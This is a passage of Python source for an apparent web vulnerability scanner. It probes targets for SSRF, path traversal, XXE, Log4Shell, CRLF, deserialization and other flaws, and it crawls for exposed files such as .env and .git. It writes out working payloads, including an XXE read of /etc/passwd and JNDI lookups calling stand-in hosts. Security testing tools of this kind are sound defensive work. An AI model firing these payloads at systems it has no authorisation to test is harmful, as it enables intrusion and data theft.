                            vulnscan['ssrf'].append({'url': ssrf_url, 'param': param, 'type': 'response-based', 'evidence': 'SSRF response detected', 'payload': payload})
                            add_finding('critical', f'SSRF: {param}',
                                sub=f'Server-Side Request Forgery on ?{param}=', asset=ssrf_url,
                                cvss='9.1', exploit='PUBLIC', owasp='A10', mitre='T1552',
                                details=f'Type: Server-Side Request Forgery\nPayload: {payload}\nInternal resource accessed\nURL: {ssrf_url}\n\nRemediation: Validate and whitelist all URLs. Block internal IP ranges.')
                            log('err', f'[VULNSCAN] SSRF on ?{param}=')
                            break
                except Exception:
                    pass

        # ═══════════════════════════════════════════════════════════════════════
        # 6. OPEN REDIRECT TESTING
        # ═══════════════════════════════════════════════════════════════════════
        log('info', '[VULNSCAN] Testing Open Redirect vectors...')
        for param in ['redirect', 'return', 'next', 'dest', 'destination', 'redir',
                       'redirect_uri', 'url', 'link', 'goto', 'checkout_url', 'ref', 'uri'][:8]:
            if not scan_state.get('scanning'):
                break

            for payload in redirect_payloads[:6]:
                redir_url = f'{base_url}/?{param}={payload}'
                try:
                    r, _ = timed_request(redir_url)
                    if r and r.status_code in (301, 302, 303, 307, 308):
                        loc = r.headers.get('Location', '')
                        if 'evil.com' in loc or 'javascript:' in loc or 'data:' in loc:
                            vulnscan['open_redirect'].append({'url': redir_url, 'param': param, 'evidence': f'Redirects to: {loc}', 'payload': payload})
                            add_finding('medium', f'Open Redirect: {param}',
                                sub=f'Open redirect on ?{param}=', asset=redir_url,
                                cvss='6.1', exploit='PUBLIC', owasp='A01', mitre='T1036',
                                details=f'Type: Open Redirect\nPayload: {payload}\nRedirects to: {loc}\nURL: {redir_url}\n\nRemediation: Validate redirect URLs against a whitelist of allowed domains.')
                            log('err', f'[VULNSCAN] Open Redirect on ?{param}=')
                            break
                except Exception:
                    pass

        # ═══════════════════════════════════════════════════════════════════════
        # 7. PATH TRAVERSAL / LFI TESTING
        # ═══════════════════════════════════════════════════════════════════════
        log('info', '[VULNSCAN] Testing Path Traversal vectors...')
        for param in ['file', 'path', 'page', 'include', 'template', 'view', 'document',
                       'folder', 'root', 'pg', 'style', 'pdf', 'lang', 'cmd'][:8]:
            if not scan_state.get('scanning'):
                break

            for payload in path_traversal_payloads[:6]:
                pt_url = f'{base_url}/?{param}={payload}'
                try:
                    r, _ = timed_request(pt_url)
                    if r:
                        lfi_indicators = ['root:', '[boot loader]', 'daemon:', 'nobody:',
                                          'windows', 'system32', '[fonts]', 'for 16-bit']
                        if any(x in r.text.lower() for x in lfi_indicators):
                            vulnscan['path_traversal'].append({'url': pt_url, 'param': param, 'evidence': 'File content disclosed', 'payload': payload})
                            add_finding('critical', f'Path Traversal / LFI: {param}',
                                sub=f'Local file inclusion on ?{param}=', asset=pt_url,
                                cvss='7.5', exploit='PUBLIC', owasp='A01', mitre='T1083',
                                details=f'Type: Path Traversal / Local File Inclusion\nPayload: {payload}\nFile system content disclosed\nURL: {pt_url}\n\nRemediation: Use a whitelist of allowed files. Never pass user input directly to file operations.')
                            log('err', f'[VULNSCAN] Path Traversal on ?{param}=')
                            break
                except Exception:
                    pass

        # ═══════════════════════════════════════════════════════════════════════
        # 8. NOSQL INJECTION TESTING
        # ═══════════════════════════════════════════════════════════════════════
        log('info', '[VULNSCAN] Testing NoSQL Injection vectors...')
        for param in ['user', 'username', 'email', 'name', 'id', 'query', 'search'][:6]:
            if not scan_state.get('scanning'):
                break

            for payload in nosql_payloads[:4]:
                nosql_url = f'{base_url}/?{param}={payload}'
                try:
                    r, _ = timed_request(nosql_url)
                    if r and r.status_code == 200 and len(r.text) > 1000:
                        vulnscan['nosqli'].append({'url': nosql_url, 'param': param, 'evidence': 'NoSQL injection possible', 'payload': payload})
                        add_finding('high', f'NoSQL Injection: {param}',
                            sub=f'NoSQL injection on ?{param}=', asset=nosql_url,
                            cvss='8.0', exploit='PUBLIC', owasp='A03', mitre='T1190',
                            details=f'Type: NoSQL Injection\nPayload: {payload}\nURL: {nosql_url}\n\nRemediation: Sanitize and validate all input. Use parameterized queries for database operations.')
                        log('err', f'[VULNSCAN] NoSQLi on ?{param}=')
                        break
                except Exception:
                    pass

        # ═══════════════════════════════════════════════════════════════════════
        # 9. HTTP REQUEST SMUGGLING
        # ═══════════════════════════════════════════════════════════════════════
        log('info', '[VULNSCAN] Testing HTTP Request Smuggling...')
        try:
            import socket as _sock
            for smuggle in http_smuggling_payloads[:2]:
                if not scan_state.get('scanning'):
                    break
                try:
                    sock = _sock.socket(_sock.AF_INET, _sock.SOCK_STREAM)
                    sock.settimeout(5)
                    sock.connect((target, 443))
                    ctx = ssl.create_default_context()
                    ctx.check_hostname = False
                    ctx.verify_mode = ssl.CERT_NONE
                    ssock = ctx.wrap_socket(sock, server_hostname=target)

                    payload_str = f'POST / HTTP/1.1\r\nHost: {target}\r\n'
                    for h, v in smuggle['headers'].items():
                        payload_str += f'{h}: {v}\r\n'
                    payload_str += f'\r\n{smuggle["body"]}'
                    ssock.send(payload_str.encode())
                    try:
                        resp = ssock.recv(4096).decode(errors='ignore')
                        if '200' in resp or '302' in resp:
                            vulnscan['http_smuggling'].append({'type': smuggle['name'], 'evidence': 'Server accepted conflicting headers'})
                    except Exception:
                        pass
                    ssock.close()
                except Exception:
                    pass
        except Exception:
            pass

        # ═══════════════════════════════════════════════════════════════════════
        # 10. HOST HEADER INJECTION
        # ═══════════════════════════════════════════════════════════════════════
        log('info', '[VULNSCAN] Testing Host Header Injection...')
        for payload in host_injection_payloads[:4]:
            if not scan_state.get('scanning'):
                break
            try:
                r, _ = timed_request(base_url, extra_headers={'Host': payload})
                if r and r.status_code in (200, 301, 302):
                    # Check if the injected host appears in response
                    if payload.split('/')[0] in r.text or payload in r.headers.get('Location', ''):
                        vulnscan['host_injection'].append({'host': payload, 'evidence': 'Host header reflected in response'})
                        add_finding('high', f'Host Header Injection: {payload}',
                            sub=f'Host header injection with value: {payload}', asset=base_url,
                            cvss='7.0', owasp='A03', mitre='T1190',
                            details=f'Type: Host Header Injection\nInjected Host: {payload}\nThe server reflected the injected host in the response.\nURL: {base_url}\n\nRemediation: Validate the Host header against a whitelist of allowed domains.')
                        log('err', f'[VULNSCAN] Host injection: {payload}')
                        break
            except Exception:
                pass

        # ═══════════════════════════════════════════════════════════════════════
        # 11. CACHE POISONING
        # ═══════════════════════════════════════════════════════════════════════
        log('info', '[VULNSCAN] Testing Cache Poisoning vectors...')
        cache_headers_to_test = [
            ('X-Forwarded-Host', 'evil.com'),
            ('X-Original-URL', '/admin'),
            ('X-Rewrite-URL', '/admin'),
            ('X-Forwarded-Scheme', 'https'),
        ]
        for hdr, val in cache_headers_to_test:
            if not scan_state.get('scanning'):
                break
            try:
                r, _ = timed_request(base_url, extra_headers={hdr: val})
                if r:
                    cache_indicators = ['x-cache', 'cf-cache-status', 'x-cache-hits', 'age', 'x-varnish']
                    has_cache = any(h in [k.lower() for k in r.headers.keys()] for h in cache_indicators)
                    if has_cache and val in r.text:
                        vulnscan['cache_poisoning'].append({'header': hdr, 'value': val, 'evidence': 'Reflected in cached response'})
                        add_finding('high', f'Web Cache Poisoning: {hdr}',
                            sub=f'Cache poisoning via {hdr}: {val}', asset=base_url,
                            cvss='6.0', owasp='A05', mitre='T1190',
                            details=f'Type: Web Cache Poisoning\nHeader: {hdr}: {val}\nInjected value reflected in potentially cached response.\nURL: {base_url}\n\nRemediation: Normalize or strip unkeyed headers. Validate Host header.')
                        log('err', f'[VULNSCAN] Cache poisoning via {hdr}')
                        break
            except Exception:
                pass

        # ═══════════════════════════════════════════════════════════════════════
        # 12. LDAP INJECTION
        # ═══════════════════════════════════════════════════════════════════════
        log('info', '[VULNSCAN] Testing LDAP Injection vectors...')
        for param in ['user', 'username', 'name', 'cn', 'uid', 'filter', 'search'][:4]:
            if not scan_state.get('scanning'):
                break
            for payload in ldap_payloads[:3]:
                ldap_url = f'{base_url}/?{param}={payload}'
                try:
                    r, _ = timed_request(ldap_url)
                    if r:
                        ldap_errors = ['ldap', 'LDAP', 'Invalid DN', 'Search is not valid',
                                       'javax.naming', 'com.sun.jndi', 'NamingException']
                        if any(e in r.text for e in ldap_errors):
                            vulnscan['ldap_injection'].append({'url': ldap_url, 'param': param, 'evidence': 'LDAP error disclosed', 'payload': payload})
                            add_finding('high', f'LDAP Injection: {param}',
                                sub=f'LDAP injection on ?{param}=', asset=ldap_url,
                                cvss='8.0', owasp='A03', mitre='T1190',
                                details=f'Type: LDAP Injection\nPayload: {payload}\nLDAP error in response\nURL: {ldap_url}\n\nRemediation: Use parameterized LDAP queries. Escape special LDAP characters.')
                            log('err', f'[VULNSCAN] LDAP injection on ?{param}=')
                            break
                except Exception:
                    pass

        # ═══════════════════════════════════════════════════════════════════════
        # 13. XPATH INJECTION
        # ═══════════════════════════════════════════════════════════════════════
        log('info', '[VULNSCAN] Testing XPath Injection vectors...')
        for param in ['user', 'id', 'name', 'search', 'query', 'login'][:4]:
            if not scan_state.get('scanning'):
                break
            for payload in xpath_payloads[:3]:
                xpath_url = f'{base_url}/?{param}={payload}'
                try:
                    r, _ = timed_request(xpath_url)
                    if r:
                        xpath_errors = ['xpath', 'XPath', 'xmlXPath', 'SimpleXML',
                                        'DOMDocument', 'XPathException', 'Invalid expression']
                        if any(e in r.text for e in xpath_errors):
                            vulnscan['xpath_injection'].append({'url': xpath_url, 'param': param, 'evidence': 'XPath error disclosed', 'payload': payload})
                            add_finding('high', f'XPath Injection: {param}',
                                sub=f'XPath injection on ?{param}=', asset=xpath_url,
                                cvss='7.5', owasp='A03', mitre='T1190',
                                details=f'Type: XPath Injection\nPayload: {payload}\nXPath error in response\nURL: {xpath_url}\n\nRemediation: Use parameterized XPath queries. Sanitize input.')
                            log('err', f'[VULNSCAN] XPath injection on ?{param}=')
                            break
                except Exception:
                    pass

        # ═══════════════════════════════════════════════════════════════════════
        # 14. PROTOTYPE POLLUTION (JSON endpoints)
        # ═══════════════════════════════════════════════════════════════════════
        log('info', '[VULNSCAN] Testing Prototype Pollution...')
        for param in ['data', 'input', 'json', 'config', 'settings', 'options'][:4]:
            if not scan_state.get('scanning'):
                break
            for payload in proto_payloads[:2]:
                pp_url = f'{base_url}/?{param}={payload}'
                try:
                    r, _ = timed_request(pp_url)
                    if r and r.status_code == 200:
                        vulnscan['prototype_pollution'].append({'url': pp_url, 'param': param, 'evidence': 'Accepted prototype payload', 'payload': payload[:60]})
                        add_finding('medium', f'Prototype Pollution: {param}',
                            sub=f'Prototype pollution on ?{param}=', asset=pp_url,
                            cvss='6.5', owasp='A03', mitre='T1059',
                            details=f'Type: Prototype Pollution\nPayload: {payload}\nURL: {pp_url}\nManual verification required.\n\nRemediation: Use Map instead of plain objects. Freeze prototypes.')
                        log('warn', f'[VULNSCAN] Prototype pollution on ?{param}=')
                        break
                except Exception:
                    pass

        # ═══════════════════════════════════════════════════════════════════════
        # 15. GRAPHQL INJECTION TESTING
        # ═══════════════════════════════════════════════════════════════════════
        log('info', '[VULNSCAN] Testing GraphQL endpoints...')
        graphql_paths = ['/graphql', '/graphiql', '/api/graphql', '/v1/graphql',
                         '/query', '/gql', '/_graphql']
        for gql_path in graphql_paths:
            if not scan_state.get('scanning'):
                break
            try:
                # Introspection query
                introspection = '{"query":"{__schema{types{name,fields{name}}}}"}'
                r, _ = timed_request(f'{base_url}{gql_path}', method='POST',
                                     data=introspection, extra_headers={'Content-Type': 'application/json'})
                if r and r.status_code == 200 and '__schema' in r.text:
                    vulnscan['graphql_injection'].append({'url': f'{base_url}{gql_path}', 'type': 'introspection', 'evidence': 'GraphQL introspection enabled'})
                    add_finding('medium', f'GraphQL Introspection Enabled: {gql_path}',
                        sub=f'GraphQL introspection query returned schema', asset=f'{base_url}{gql_path}',
                        cvss='5.3', owasp='A01', mitre='T1592',
                        details=f'Type: GraphQL Introspection\nEndpoint: {gql_path}\nIntrospection query returned full schema.\n\nRemediation: Disable introspection in production. Use persisted queries.')
                    log('warn', f'[VULNSCAN] GraphQL introspection at {gql_path}')

                # Test for injection via GraphQL
                sqli_gql = '{"query":"{ user(id: \\"1 OR 1=1\\") { name } }"}'
                r2, _ = timed_request(f'{base_url}{gql_path}', method='POST',
                                      data=sqli_gql, extra_headers={'Content-Type': 'application/json'})
                if r2:
                    for err in sqli_errors[:5]:
                        if err.lower() in r2.text.lower():
                            vulnscan['graphql_injection'].append({'url': f'{base_url}{gql_path}', 'type': 'sql-injection', 'evidence': f'SQL error: {err}'})
                            add_finding('critical', f'GraphQL SQL Injection: {gql_path}',
                                sub=f'SQL injection via GraphQL query', asset=f'{base_url}{gql_path}',
                                cvss='9.8', owasp='A03', mitre='T1190',
                                details=f'Type: GraphQL SQL Injection\nEndpoint: {gql_path}\nError: {err}')
                            log('err', f'[VULNSCAN] GraphQL SQLi at {gql_path}')
                            break
            except Exception:
                pass

        # ═══════════════════════════════════════════════════════════════════════
        # 16. JWT ATTACK TESTING
        # ═══════════════════════════════════════════════════════════════════════
        log('info', '[VULNSCAN] Testing JWT vulnerabilities...')
        # Look for JWT tokens in cookies and headers
        try:
            r, _ = timed_request(base_url)
            if r:
                jwt_indicators = []
                # Check cookies for JWT
                for cookie in r.cookies:
                    cookie_val = cookie.value
                    if cookie_val.startswith('eyJ'):
                        jwt_indicators.append(('cookie', cookie.name, cookie_val[:50]))
                # Check for JWT in response body
                jwt_matches = re.findall(r'eyJ[a-zA-Z0-9_-]+\.eyJ[a-zA-Z0-9_-]+\.[a-zA-Z0-9_-]+', r.text)
                for jwt in jwt_matches[:3]:
                    jwt_indicators.append(('body', 'jwt', jwt[:50]))

                for source, name, token_preview in jwt_indicators:
                    # Try alg:none attack
                    try:
                        import base64 as b64
                        # Decode header
                        header_b64 = token_preview.split('.')[0] + '=='
                        try:
                            header_json = b64.urlsafe_b64decode(header_b64).decode()
                        except Exception:
                            header_json = '{}'
                        if 'alg' in header_json:
                            vulnscan['jwt_attacks'].append({'source': source, 'name': name, 'type': 'detected', 'header': header_json[:100]})
                            add_finding('info', f'JWT Token Detected: {name}',
                                sub=f'JWT found in {source}: {name}', asset=base_url,
                                owasp='A07', mitre='T1539',
                                details=f'Type: JWT Token Detected\nSource: {source}\nName: {name}\nHeader: {header_json[:200]}\n\nManual testing recommended: alg:none, key confusion, weak secret brute-force.')
                            log('ok', f'[VULNSCAN] JWT found in {source}: {name}')
                    except Exception:
                        pass
        except Exception:
            pass

        # ═══════════════════════════════════════════════════════════════════════
        # 17. XXE TESTING (Advanced)
        # ═══════════════════════════════════════════════════════════════════════
        log('info', '[VULNSCAN] Testing XXE vectors...')
        xxe_endpoints = ['/api', '/api/v1', '/api/upload', '/upload', '/xml', '/soap', '/wsdl']
        for ep in xxe_endpoints:
            if not scan_state.get('scanning'):
                break
            xxe_payload = '<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><root>&xxe;</root>'
            try:
                r, _ = timed_request(f'{base_url}{ep}', method='POST', data=xxe_payload,
                                     extra_headers={'Content-Type': 'application/xml'})
                if r and ('root:' in r.text or 'daemon:' in r.text):
                    vulnscan['xxe_advanced'].append({'url': f'{base_url}{ep}', 'type': 'file-read', 'evidence': 'File content disclosed via XXE'})
                    add_finding('critical', f'XXE File Read: {ep}',
                        sub=f'XML External Entity injection at {ep}', asset=f'{base_url}{ep}',
                        cvss='9.1', exploit='PUBLIC', owasp='A05', mitre='T1203',
                        details=f'Type: XML External Entity (XXE)\nEndpoint: {ep}\nSuccessfully read /etc/passwd via XXE.\n\nRemediation: Disable external entity processing in XML parser. Use JSON instead of XML.')
                    log('err', f'[VULNSCAN] XXE at {ep}')
                    break
            except Exception:
                pass

        # ═══════════════════════════════════════════════════════════════════════
        # 18. LOG4SHELL DETECTION
        # ═══════════════════════════════════════════════════════════════════════
        log('info', '[VULNSCAN] Testing Log4Shell (CVE-2021-44228)...')
        log4j_payloads = [
            '${jndi:ldap://log4shell.scan/callback}',
            '${${lower:j}ndi:ldap://test.com/a}',
            '${jndi:${lower:l}${lower:d}${lower:a}${lower:p}://test.com/a}',
            '${${::-j}${::-n}${::-d}${::-i}:${::-l}${::-d}${::-a}${::-p}://test.com/a}',
            '${${env:BARFOO:-j}ndi${env:BARFOO:-:}${env:BARFOO:-l}dap${env:BARFOO:-://}test.com/a}',
            '${jndi:${lower:l}${lower:d}${lower:a}${lower:p}://127.0.0.1#test.com/a}',
        ]
        for param in test_params[:6]:
            if not scan_state.get('scanning'):
                break
            for payload in log4j_payloads[:3]:
                l4j_url = f'{base_url}/?{param}={payload}'
                try:
                    r, _ = timed_request(l4j_url, extra_headers={
                        'X-Api-Version': payload, 'User-Agent': payload,
                        'X-Forwarded-For': payload, 'Referer': payload,
                    })
                except Exception:
                    pass

        # ═══════════════════════════════════════════════════════════════════════
        # 19. HEADER INJECTION (CRLF)
        # ═══════════════════════════════════════════════════════════════════════
        log('info', '[VULNSCAN] Testing Header Injection...')
        for param in ['url', 'redirect', 'return', 'next', 'callback', 'redir']:
            if not scan_state.get('scanning'):
                break
            hi_payloads = [
                'test%0d%0aInjected-Header: malicious',
                'test%0d%0a%0d%0a<script>alert(1)</script>',
                'test\r\nInjected-Header: malicious',
                'test\nInjected-Header: malicious',
            ]
            for payload in hi_payloads[:2]:
                hi_url = f'{base_url}/?{param}={payload}'
                try:
                    r, _ = timed_request(hi_url)
                    if r and ('Injected-Header' in r.headers or 'malicious' in str(r.headers)):
                        vulnscan['header_injection'].append({'url': hi_url, 'param': param, 'evidence': 'Header injection confirmed'})
                        add_finding('high', f'HTTP Header Injection: {param}',
                            sub=f'CRLF injection on ?{param}=', asset=hi_url,
                            cvss='6.1', exploit='PUBLIC', owasp='A03', mitre='T1190',
                            details=f'Type: CRLF / Header Injection\nPayload: {payload}\nInjected header was reflected.\nURL: {hi_url}\n\nRemediation: Sanitize all CRLF characters from user input used in headers.')
                        log('err', f'[VULNSCAN] Header Injection on ?{param}=')
                        break
                except Exception:
                    pass

        # ═══════════════════════════════════════════════════════════════════════
        # 20. MASS ASSIGNMENT TESTING
        # ═══════════════════════════════════════════════════════════════════════
        log('info', '[VULNSCAN] Testing Mass Assignment...')
        for ep in ['/api/user', '/api/profile', '/api/account', '/api/register', '/api/signup']:
            if not scan_state.get('scanning'):
                break
            for field in mass_assignment_fields[:5]:
                try:
                    data = {'username': 'testuser', field: 'true'}
                    r, _ = timed_request(f'{base_url}{ep}', method='POST', data=data,
                                         extra_headers={'Content-Type': 'application/json'})
                    if r and r.status_code in (200, 201):
                        vulnscan['mass_assignment'].append({'url': f'{base_url}{ep}', 'field': field, 'evidence': f'Accepted {field} field'})
                        add_finding('high', f'Mass Assignment: {ep}',
                            sub=f'Field "{field}" accepted without validation', asset=f'{base_url}{ep}',
                            cvss='7.5', owasp='A04', mitre='T1098',
                            details=f'Type: Mass Assignment\nEndpoint: {ep}\nField: {field}\nThe API accepted privileged field without validation.\n\nRemediation: Use allowlists for accepted fields. Never bind raw user input to models.')
                        log('err', f'[VULNSCAN] Mass assignment: {field} at {ep}')
                        break
                except Exception:
                    pass

        # ═══════════════════════════════════════════════════════════════════════
        # 21. DESERIALIZATION TESTING
        # ═══════════════════════════════════════════════════════════════════════
        log('info', '[VULNSCAN] Testing Deserialization...')
        deser_endpoints = ['/api/import', '/api/upload', '/api/data', '/api/object', '/api/restore']
        for ep in deser_endpoints:
            if not scan_state.get('scanning'):
                break
            # Java serialized object header
            java_payload = b'\xac\xed\x00\x05'
            # PHP serialized payload
            php_payload = 'O:8:"stdClass":0:{}'
            # Python pickle
            python_payload = b'\x80\x04\x95\x05\x00\x00\x00\x00\x00\x00\x00}\x94.'
            try:
                r, _ = timed_request(f'{base_url}{ep}', method='POST', data=java_payload,
                                     extra_headers={'Content-Type': 'application/x-java-serialized-object'})
                if r and r.status_code not in (400, 404, 405, 415):
                    vulnscan['deserialization'].append({'url': f'{base_url}{ep}', 'type': 'java', 'evidence': f'Accepted serialized input (status {r.status_code})'})
                    add_finding('high', f'Insecure Deserialization: {ep}',
                        sub=f'Java serialized object accepted at {ep}', asset=f'{base_url}{ep}',
                        cvss='8.0', owasp='A08', mitre='T1059',
                        details=f'Type: Insecure Deserialization\nEndpoint: {ep}\nAccepted Java serialized object.\n\nRemediation: Never deserialize untrusted data. Use safe serialization formats (JSON).')
                    log('err', f'[VULNSCAN] Deserialization accepted at {ep}')
            except Exception:
                pass

    except Exception as e:
        log('warn', f'[VULNSCAN] Scan error: {e}')

    total = sum(len(v) for v in vulnscan.values())
    categories = [k for k, v in vulnscan.items() if v]
    log('ok', f'[VULNSCAN] Found {total} potential vulnerabilities across {len(categories)} categories')
    with LOCK:
        scan_state['vulnscan_data'] = vulnscan
    set_progress('vulnscan', 100)

# ─── DARK WEB MODULE ──────────────────────────────────────────────────────────
def run_darkweb_module(target):
    log('info', f'[DARKWEB] Checking dark web exposure for {target}')
    darkweb = {'hibp': [], 'github': [], 'paste': [], 'note': 'Simulation mode - configure HIBP API for real results'}
    domain = target

    # NOTE: This is a simulated module for demo purposes
    # In production, this would use HaveIBeenPwned API and other services

    # Only add a single informational finding
    add_finding('info', 'Dark web exposure scan completed',
        sub=f'Checked dark web sources for {domain}. Configure HIBP_API_KEY for actual breach data.',
        asset=domain, owasp='A05',
        details='This module requires API keys for HaveIBeenPwned and other services. Currently running in simulation mode.')

    log('ok', f'[DARKWEB] Scan completed (simulation mode - configure HIBP_API_KEY for real results)')
    with LOCK:
        scan_state['darkweb_data'] = darkweb
    set_progress('darkweb', 100)

# ─── WEB CRAWLER MODULE ──────────────────────────────────────────────────────
def run_web_crawler_module(target):
    log('info', f'[CRAWL] Starting web crawler on {target}')
    crawl_data = {
        'urls': [],
        'forms': [],
        'inputs': [],
        'endpoints': [],
        'js_files': [],
        'api_endpoints': [],
        'admin_panels': [],
        'sensitive_files': [],
        'comments': [],
        'emails': [],
        'internal_links': [],
        'external_links': [],
        'graphql_endpoints': [],
        'websocket_endpoints': [],
        'sitemap_urls': [],
        'robots_paths': [],
        'parameters': [],
    }

    if not REQUESTS_AVAILABLE:
        log('warn', '[CRAWL] requests library not available')
        with LOCK:
            scan_state['crawl_data'] = crawl_data
        set_progress('crawl', 100)
        return

    visited = set()
    urls_to_visit = [f'https://{target}']
    max_urls = 100
    max_depth = 3

    # Common sensitive paths to check
    sensitive_paths = [
        '/admin', '/administrator', '/wp-admin', '/login', '/panel',
        '/.env', '/.git', '/.svn', '/config.php', '/config.yml',
        '/robots.txt', '/sitemap.xml', '/.htaccess', '/web.config',
        '/phpinfo.php', '/info.php', '/test.php', '/debug',
        '/api', '/api/v1', '/api/v2', '/swagger', '/docs',
        '/backup', '/db', '/database', '/sql', '/dump',
        '/cgi-bin', '/scripts', '/bin', '/tmp', '/temp',
        '/uploads', '/upload', '/files', '/media', '/static',
        '/console', '/shell', '/cmd', '/exec', '/run',
        '/phpmyadmin', '/adminer', '/pgadmin', '/mongo-express',
        '/.well-known/security.txt', '/security.txt',
        '/crossdomain.xml', '/clientaccesspolicy.xml',
        '/wp-login.php', '/wp-config.php', '/xmlrpc.php',
        '/server-status', '/server-info', '/.aws', '/.azure',
    ]

    # File extensions to track
    interesting_extensions = ['.js', '.json', '.xml', '.yml', '.yaml', '.env', '.config', '.bak', '.old', '.log', '.sql', '.db']

    def extract_links(html, base_url):
        """Extract links from HTML content"""
        links = []
        # Simple regex-based extraction
        href_pattern = r'href=["\']([^"\']+)["\']'
        src_pattern = r'src=["\']([^"\']+)["\']'
        action_pattern = r'action=["\']([^"\']+)["\']'

        for pattern in [href_pattern, src_pattern, action_pattern]:
            matches = re.findall(pattern, html, re.IGNORECASE)
            for match in matches:
                if match.startswith(('http://', 'https://')):
                    links.append(match)
                elif match.startswith('/'):
                    links.append(f'https://{target}{match}')
                elif not match.startswith(('#', 'javascript:', 'mailto:', 'tel:')):
                    links.append(f'https://{target}/{match}')
        return links

    def extract_forms(html):
        """Extract form details from HTML"""
        forms = []
        form_pattern = r'<form[^>]*>(.*?)</form>'
        input_pattern = r'<input[^>]*name=["\']([^"\']+)["\'][^>]*>'

        for form_match in re.finditer(form_pattern, html, re.DOTALL | re.IGNORECASE):
            form_html = form_match.group(0)
            inputs = re.findall(input_pattern, form_html, re.IGNORECASE)
            action_match = re.search(r'action=["\']([^"\']+)["\']', form_html, re.IGNORECASE)
            method_match = re.search(r'method=["\']([^"\']+)["\']', form_html, re.IGNORECASE)

            forms.append({
                'action': action_match.group(1) if action_match else 'current',
                'method': method_match.group(1) if method_match else 'GET',
                'inputs': inputs
            })
        return forms

    def extract_comments(html):
        """Extract HTML comments"""
        return re.findall(r'<!--(.*?)-->', html, re.DOTALL)

    def extract_emails(html):
        """Extract email addresses"""
        return list(set(re.findall(r'[a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\.[a-zA-Z]{2,}', html)))

    def check_sensitive_files(url):
        """Check for sensitive files"""
        found = []
        for path in sensitive_paths[:30]:  # Limit to avoid too many requests
            try:
                check_url = f'https://{target}{path}'
                r = req_lib.get(check_url, timeout=3, verify=False, allow_redirects=False)
                if r.status_code in (200, 301, 302, 403):
                    found.append({'path': path, 'status': r.status_code, 'size': len(r.content)})
                    if r.status_code == 200:
                        log('warn', f'[CRAWL] Found accessible: {path}')
            except:
                pass
        return found

    # ── robots.txt parsing ──
    try:
        r = req_lib.get(f'https://{target}/robots.txt', timeout=5, verify=False)
        if r.status_code == 200:
            for line in r.text.splitlines():
                line = line.strip()
                if line.lower().startswith('disallow:'):
                    path = line.split(':', 1)[1].strip()
                    if path:
                        crawl_data['robots_paths'].append({'type': 'disallow', 'path': path})
                elif line.lower().startswith('allow:'):
                    path = line.split(':', 1)[1].strip()
                    if path:
                        crawl_data['robots_paths'].append({'type': 'allow', 'path': path})
                elif line.lower().startswith('sitemap:'):
                    sm_url = line.split(':', 1)[1].strip()
                    crawl_data['robots_paths'].append({'type': 'sitemap', 'path': sm_url})
            log('ok', f'[CRAWL] Parsed robots.txt: {len(crawl_data["robots_paths"])} directives')
    except Exception as e:
        log('debug', f'[CRAWL] robots.txt not available: {e}')

    # ── sitemap.xml parsing ──
    for sitemap_path in ['/sitemap.xml', '/sitemap_index.xml']:
        try:
            r = req_lib.get(f'https://{target}{sitemap_path}', timeout=5, verify=False)
            if r.status_code == 200:
                urls = re.findall(r'<loc>(.*?)</loc>', r.text, re.IGNORECASE)
                for u in urls[:100]:
                    if u not in crawl_data['sitemap_urls']:
                        crawl_data['sitemap_urls'].append(u)
                        if target in u and u not in urls_to_visit and u not in visited:
                            urls_to_visit.append(u)
                log('ok', f'[CRAWL] Sitemap {sitemap_path}: {len(urls)} URLs')
        except Exception:
            pass

    # ── wayback URL integration ──
    try:
        with LOCK:
            wayback_urls = list(scan_state.get('wayback_urls', []))
        if wayback_urls:
            added = 0
            for wb_url in wayback_urls[:50]:
                if target in wb_url and wb_url not in urls_to_visit and wb_url not in visited:
                    urls_to_visit.append(wb_url)
                    added += 1
            log('ok', f'[CRAWL] Added {added} wayback URLs to crawl queue')
    except Exception:
        pass

    # Main crawling loop
    depth = 0
    while urls_to_visit and len(visited) < max_urls and depth < max_depth:
        current_batch = urls_to_visit[:10]
        urls_to_visit = urls_to_visit[10:]

        for url in current_batch:
            if url in visited:
                continue

            # Skip external URLs
            if target not in url:
                continue

            visited.add(url)

            try:
                r = req_lib.get(url, timeout=8, verify=False, headers={
                    'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
                })

                if r.status_code == 200:
                    crawl_data['urls'].append({'url': url, 'status': r.status_code, 'type': r.headers.get('content-type', '')})

                    # Only parse HTML content
                    if 'text/html' in r.headers.get('content-type', ''):
                        html = r.text

                        # Extract links
                        links = extract_links(html, url)
                        for link in links:
                            if target in link and link not in visited:
                                urls_to_visit.append(link)
                            elif target not in link:
                                crawl_data['external_links'].append(link)

                        # Extract forms
                        forms = extract_forms(html)
                        crawl_data['forms'].extend(forms)

                        # Extract comments
                        comments = extract_comments(html)
                        for comment in comments:
                            comment = comment.strip()
                            if comment and len(comment) > 5:
                                crawl_data['comments'].append({'url': url, 'comment': comment[:200]})

                        # Extract emails
                        emails = extract_emails(html)
                        crawl_data['emails'].extend(emails)

                        # Check for JavaScript files
                        js_files = re.findall(r'src=["\']([^"\']*\.js[^"\']*)["\']', html, re.IGNORECASE)
                        crawl_data['js_files'].extend(js_files)

                        # Check for API endpoints
                        api_patterns = re.findall(r'["\'](/api/[^"\']+)["\']', html, re.IGNORECASE)
                        crawl_data['api_endpoints'].extend(api_patterns)

                        # Look for input fields
                        input_names = re.findall(r'name=["\']([^"\']+)["\']', html, re.IGNORECASE)
                        crawl_data['inputs'].extend(input_names)

                        # Check for GraphQL references
                        graphql_refs = re.findall(r'(?:graphql|graphiql|gql)[^\s"\'<>]*', html, re.IGNORECASE)
                        for gq in graphql_refs:
                            if gq not in crawl_data['graphql_endpoints']:
                                crawl_data['graphql_endpoints'].append(gq)

                        # Deep parse JS files for endpoints and secrets
                        for js_src in js_files[:5]:
                            try:
                                if js_src.startswith('/'):
                                    js_url = f'https://{target}{js_src}'
                                elif js_src.startswith('//'):
                                    js_url = f'https:{js_src}'
                                elif js_src.startswith('http'):
                                    js_url = js_src
                                else:
                                    continue
                                js_r = req_lib.get(js_url, timeout=5, verify=False)
                                js_text = js_r.text

                                # Extract API endpoints from JS
                                js_apis = re.findall(r'["\'](/(?:api|v[12]|rest|graphql|service|endpoint|webhook)[a-zA-Z0-9_/-]*)["\']', js_text, re.IGNORECASE)
                                for ep in js_apis:
                                    if ep not in crawl_data['api_endpoints']:
                                        crawl_data['api_endpoints'].append(ep)

                                # Extract WebSocket endpoints
